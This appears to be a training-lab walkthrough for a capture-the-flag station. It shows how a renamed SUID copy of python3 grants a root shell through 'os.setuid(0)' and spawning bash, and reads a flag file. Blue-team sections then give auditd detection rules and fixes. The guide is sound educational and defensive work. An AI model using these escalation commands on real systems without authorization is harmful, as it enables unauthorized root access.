# C01 · Station B — GTFOBins: SUID interpreter (`suid-python`)

> **Chapter:** [[Chapter-01-Overview]] · **Previous:** [[C01-Station-A-GTFOBins-find]] · **Next:** [[C01-Station-C-PATH-Hijack]]
> **Host:** `hollow-fileproc-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`
> **Difficulty:** ★☆☆☆ · **Primitive:** a SUID copy of `python3` — the interpreter happily runs *your* code with root's effective UID.

---

## 1. Mission brief (in-world)

Intel from Station A pointed at a second SUID oddity on `hollow-fileproc-01`: a renamed copy of `python3` sitting in `/usr/local/bin`. If that's really root's interpreter wearing a disguise, you don't need a GTFOBins "trick" — you just write Python. Make the interpreter give you root, then read `/root/flag.txt`.

---

## 2. Recon

You're on the box as `labuser1`. First, confirm which binaries root has handed you by mistake. The one Chapter 01 walkthrough command is this:

```bash
labuser1@hollow-fileproc-01:~$ find / -perm -4000 -type f 2>/dev/null
```

Flag-by-flag:

| Token | Meaning |
|-------|---------|
| `/` | Start walking the whole filesystem — SUID bugs hide anywhere, not just `/usr/bin`. |
| `-perm -4000` | Match files whose mode has the **SUID bit** (octal `4000`) set. The leading dash means "at least these bits" — so `4755`, `4711`, `6755` all match. |
| `-type f` | Regular files only. Skip directories and symlinks. |
| `2>/dev/null` | Throw away `stderr`. `find` yells about every unreadable directory on the way down; those errors drown the real output. |

Expected (abridged, non-Station entries omitted for clarity):

```text
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
/usr/bin/su
/usr/bin/sudo
/usr/bin/passwd
...
```

The five `/usr/local/bin/*` entries are the five stations of this chapter. The one that screams "I am an interpreter" is `suid-python`. Look harder:

```bash
labuser1@hollow-fileproc-01:~$ ls -l /usr/local/bin/suid-python
-rwsr-xr-x 1 root root 8019880 Jan  1 00:00 /usr/local/bin/suid-python
```

Read the perm string left to right:

| Char(s) | Meaning |
|---------|---------|
| `-` | Regular file. |
| `rws` | Owner (`root`) can read/write/execute, and the `s` where an `x` would sit is the **SUID bit**. |
| `r-x` | Group can read + execute, not write. |
| `r-x` | Everyone else can read + execute. |
| `root root` | Owner **and** group are root. You own nothing here. |

So: a world-executable, root-owned, SUID-enabled binary. Now confirm it is in fact Python:

```bash
labuser1@hollow-fileproc-01:~$ file /usr/local/bin/suid-python
/usr/local/bin/suid-python: ELF 64-bit LSB pie executable, x86-64, ...
```

```bash
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python --version
Python 3.12.3
```

- `file` reads the first few bytes and tells you the type. It will match `/usr/bin/python3` exactly, because the lab literally `cp`'d that binary to a new path and `chmod`'d it SUID (see the Dockerfile).
- `--version` is the fastest "yes, it's really Python" check — no code execution surprise, no `-c "import sys"` boilerplate.

You have everything you need: a SUID copy of a **scripting interpreter**.

---

## 3. The flaw (one sentence)

A SUID interpreter runs arbitrary code you supply with `euid=0`, so whatever you write in Python executes as root — `-c "import os; os.setuid(0); os.system('/bin/sh')"` is the whole exploit.

---

## 4. The exploit

Two moves. Open a Python that is already root, then tell that Python to hand you a root shell.

### 4a. Prove the interpreter is already privileged

```bash
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python
Python 3.12.3 (main) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import os
>>> os.getuid(), os.geteuid()
(1001, 0)
```

What you just saw:

- `os.getuid()` is the **real** UID of the process — still `1001` (`labuser1`). The kernel remembers who launched the program.
- `os.geteuid()` is the **effective** UID — the one the kernel actually checks when you try to read `/root/flag.txt`. It is `0` because the binary has the SUID bit and root owns it.

That `0` is the whole game. The interpreter you are typing at **already has root's authority**; you just need to cash it in before you `exit()`.

### 4b. Lock in root and spawn a clean shell

Still at the `>>>` prompt, run:

```python
>>> os.setuid(0)
>>> os.system("/bin/bash")
```

```bash
root@hollow-fileproc-01:/home/labuser1# id
uid=0(root) gid=1001(labuser1) groups=1001(labuser1)
root@hollow-fileproc-01:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

Flag captured. One-shot form (fine for scripts; the interactive form is better for learning):

```bash
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Flag-by-flag:

| Token | Meaning |
|-------|---------|
| `/usr/local/bin/suid-python` | The SUID copy — **not** `/usr/bin/python3`. The real one is not SUID and will run as plain `labuser1`. |
| `-c '...'` | Python's "run this one-liner from the command line" flag. No script file needed. |
| `import os` | Pull in the standard-library UNIX bindings (`setuid`, `system`, …). |
| `os.setuid(0)` | Set the **real, effective, and saved** UIDs to `0`. Permitted here precisely because `euid` is already `0` (step 4a). |
| `os.system("/bin/bash")` | Fork a child, `execve("/bin/sh","-c","/bin/bash")`. Because all three UIDs are now `0`, bash does not drop privileges on startup. |

> You could also run `os.execl("/bin/bash", "bash", "-p")` instead of `os.system(...)`. `-p` tells bash *not* to reset `euid` back to `ruid`, so it would work even without `os.setuid(0)`. But `os.setuid(0)` + plain bash is cleaner: root everywhere, no `-p` gymnastics, no "why is my shell acting weird" confusion.

---

## 5. Why it works (the mechanic)

Three facts stacked:

1. **The SUID bit changes `euid`, not `ruid`.** When the kernel `execve`s a SUID binary, it sets the new process's effective UID to the file owner's UID (`0` here) while leaving the real UID (`1001`) alone. Capability checks (`open("/root/flag.txt", O_RDONLY)`, `setuid`, …) consult `euid`. That is why `os.geteuid()` reports `0` from the very first `>>>`.
2. **An interpreter executes whatever its caller supplies.** `/usr/bin/find` only runs things that look like `find` actions; `/usr/bin/passwd` only touches `/etc/shadow`. A Python interpreter has no such narrow job — its *whole purpose* is to run user code. Give it SUID and it runs your code as root.
3. **`setuid(0)` nails it down.** A shell spawned later could otherwise helpfully "de-SUID" itself (reset `euid` back to `ruid`). Once you call `os.setuid(0)` while `euid==0`, the kernel sets **all three** of real/effective/saved UID to `0`. There is no uid mismatch left for bash to "fix", so the child `/bin/bash` stays root.

### Timeline

| Time | Who | What |
|------|-----|------|
| T0 | `labuser1` | Shell runs `execve("/usr/local/bin/suid-python", ...)`. |
| T1 | kernel | Sees SUID bit; sets `euid=0`, keeps `ruid=1001`, `saved_uid=0`. |
| T2 | Python | Starts up, drops you at `>>>`. `getuid()=1001`, `geteuid()=0`. |
| T3 | you | Call `os.setuid(0)`. Permitted because `euid==0`. Now `ruid=euid=saved_uid=0`. |
| T4 | you | Call `os.system("/bin/bash")`. Fork → exec of `/bin/bash`. |
| T5 | bash | Startup does *not* detect a uid mismatch; starts as root. |
| T6 | you | `cat /root/flag.txt` → mode `600`, owner `root`, you *are* root. Flag out. |

The through-line (same as the whole chapter — see [[Chapter-01-Overview]] and the [[SUID-Privesc-Reference]]): *a SUID root binary is root's code. You win whenever you can influence what that code does.* Here you don't influence it — you **write** it.

---

## 6. Pitfalls

Five things that eat the first-timer every single time.

1. **Forgetting `os.setuid(0)` and running plain `bash`.** `/bin/bash` detects `ruid != euid` on startup and silently resets `euid` back to `ruid` — your root shell turns into `labuser1` before the first prompt. Either call `os.setuid(0)` first (recommended) or spawn `bash -p`. The same gotcha hits every SUID path in this chapter; see also Station A's `-p` flag ([[C01-Station-A-GTFOBins-find]]).
2. **Running the system `python3` by accident.** Typing `python3 -c ...` runs `/usr/bin/python3`, which is **not** SUID. You will see `uid=1001, euid=1001` and no root. Always use the full path `/usr/local/bin/suid-python` — the SUID copy is a different file.
3. **Trying `LD_PRELOAD` / `LD_LIBRARY_PATH` / `PYTHONPATH`.** When the kernel execs a SUID binary it sets `AT_SECURE=1` (secure-execution mode). The dynamic loader then **ignores** `LD_PRELOAD` and `LD_LIBRARY_PATH`, and Python's own startup strips `PYTHONPATH` and `PYTHONHOME`. If someone tells you to `LD_PRELOAD=./evil.so ./suid-python`, they're thinking of a non-SUID case — it is a no-op here. Writable **RPATH** dirs are the SUID-safe cousin and are the whole point of [[C01-Station-E-Shared-Object-Hijack]].
4. **Leaving the REPL without cashing in.** The root interpreter is ephemeral. If you type `exit()` or hit `Ctrl+D` before spawning a shell, the privilege dies with the process and you are back to `labuser1` with no way to get back without running the binary again. Spawn the shell *first*, read the flag *second*, logout *last*.
5. **Confusing real and effective UID in the output.** Even after `os.setuid(0)` and `os.system("/bin/bash")`, `id` inside the new bash will show `uid=0(root) gid=1001(labuser1) groups=1001(labuser1)`. That is correct: the UID flipped to `0` but the **group** did not — `setuid(0)` only touches UIDs, and you have not called `setgid(0)`. You can still read `/root/flag.txt` because its mode `600` is checked against the *user* (`root`). If you need a fully-root shell, add `os.setgid(0)` before the `system` call.

---

## 7. Blue-team: detect

### Spot a SUID interpreter at inventory time

```bash
sudo find / -perm -4000 -type f 2>/dev/null \
  | xargs -r file \
  | grep -Ei 'python|perl|ruby|lua|node|bash|php|awk'
```

Flag-by-flag:

| Token | Meaning |
|-------|---------|
| `-perm -4000 -type f` | Every SUID regular file on the box. |
| `2>/dev/null` | Suppress noise from unreadable branches. |
| `xargs -r file` | For each hit, print its `file(1)` type string. `-r` skips calling `file` when `find` returned nothing. |
| `grep -Ei 'python\|perl\|ruby\|...'` | Extended regex, case-insensitive. Any match is an instant audit finding — a SUID interpreter is almost never legitimate. |

### Find lookalike copies of system binaries

Station B hides as a rename. Catch the pattern directly:

```bash
sudo find /usr/local/bin /opt -type f -perm -4000 -printf '%p %s %i\n' 2>/dev/null \
  | sort
```

- `-printf '%p %s %i\n'` prints path, size, inode. A SUID binary under `/usr/local/bin` whose size exactly matches `/usr/bin/python3`, `/usr/bin/perl`, or `/bin/bash` is a copy, not a package install. Compare with `stat -c '%s' /usr/bin/python3`.

### Runtime: auditd rule for the setuid syscall

A real IR team watches `setuid(0)` coming out of anything that isn't a short list of system daemons. The minimum rule:

```bash
# /etc/audit/rules.d/suid-interp.rules
-a always,exit -F arch=b64 -S setuid -F a0=0 -F auid>=1000 -F auid!=unset -k root_setuid
```

- `-S setuid -F a0=0` — fire when the first argument (`a0`) to `setuid(2)` is `0`.
- `-F auid>=1000 -F auid!=unset` — only when a login-session user is behind it. `auid` (the loginuid) is pinned by the kernel at login and **survives `setuid(2)`**, so `labuser1`'s session keeps `auid=1001` even after `euid` flips to `0`. A naive `-F euid>=1000` filter would miss this exploit entirely, because by the time `setuid(0)` is called, the SUID bit has already raised `euid` to `0`.
- `-k root_setuid` — tag in `ausearch -k root_setuid` for triage.

Follow the key after a suspected incident and the exploit here lights up: `type=SYSCALL ... comm="suid-python" ... exe="/usr/local/bin/suid-python"`.

---

## 8. Blue-team: fix

Immediate, surgical fix — strip the SUID bit, or (safer) delete the duplicate. The real `python3` ships without SUID; the lab's copy is the only offender.

```bash
# Option 1: strip SUID in place. 4755 -> 0755.
sudo chown root:root /usr/local/bin/suid-python
sudo chmod 0755       /usr/local/bin/suid-python
ls -l /usr/local/bin/suid-python
# -rwxr-xr-x 1 root root 8019880 ... /usr/local/bin/suid-python
```

```bash
# Option 2 (recommended): remove the duplicate entirely. Nobody should
# be reaching for /usr/local/bin/suid-python -- they have /usr/bin/python3.
sudo rm /usr/local/bin/suid-python
```

Structural fix:

- **Never put the SUID bit on an interpreter.** Not `python`, not `perl`, not `ruby`, not `node`, not `bash`. A tiny SUID C wrapper that does *one* thing (and `exec*`s with a scrubbed environment) is the right way to grant a narrow privilege — that way the primitive is bounded to the wrapper's logic, not "run anything".
- Prefer `sudo` with an exact command rule (`labuser1 ALL=NOPASSWD: /usr/sbin/service nginx reload`) over SUID on a general tool.
- If a container image really needs capability X, grant **the capability** (`cap_net_bind_service`, …) with `setcap` or Docker `--cap-add`, not a SUID interpreter.
- Mount user-writable filesystems with `nosuid` so planted SUID copies there are inert (`/home`, `/tmp` on hardened servers).

---

## 9. What you learned

- **An interpreter as a privilege primitive is unbounded.** Station A needed a GTFOBins recipe; Station B needs none, because the exploit is just "write Python". If you see `suid-perl`, `suid-ruby`, `suid-node`, `suid-lua`, `suid-php`, or `suid-bash` on a target, the recipe is identical: enter `setuid(0)` + spawn a shell in that language's dialect. See [[SUID-Privesc-Reference]] for the one-liner table.
- **`euid` is the capability bit; `setuid(0)` turns `euid` into permanent root.** This is the same `ruid`/`euid`/`saved_uid` model you will meet in every SUID chain, including [[C01-Station-A-GTFOBins-find]] (`-exec /bin/sh -p`) and the cron-triggered SUID-bash primitive in [[C02-Station-A-Writable-Cron-Script]].
- **Secure-execution mode is a real defense — against the wrong attack.** `LD_PRELOAD` and `PYTHONPATH` are neutered for SUID, so beginners who try them fail. The attack that *does* survive secure-execution is a trusted-but-attacker-writable search path — exactly the writable **RPATH** of [[C01-Station-E-Shared-Object-Hijack]].
- **Through-line of this chapter:** if you can control what root's code does, you *are* root. Here you control it by writing it. In [[C01-Station-C-PATH-Hijack]] you control which `du` it finds. In [[C01-Station-D-Command-Injection]] you control the string it hands to `/bin/sh`. Different surface, same principle.
- **Blue-team mental model:** every SUID binary is a trusted computing base. The right question is never "is it broken?" — it's "what is the smallest thing this binary is allowed to do, and does it ever deviate?" Interpreters answer the second half with "literally anything", which is why they fail audit on sight.

---

> Up next: [[C01-Station-C-PATH-Hijack]] — root trusting your `$PATH`.
> Reference: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]] · [[Glossary]]
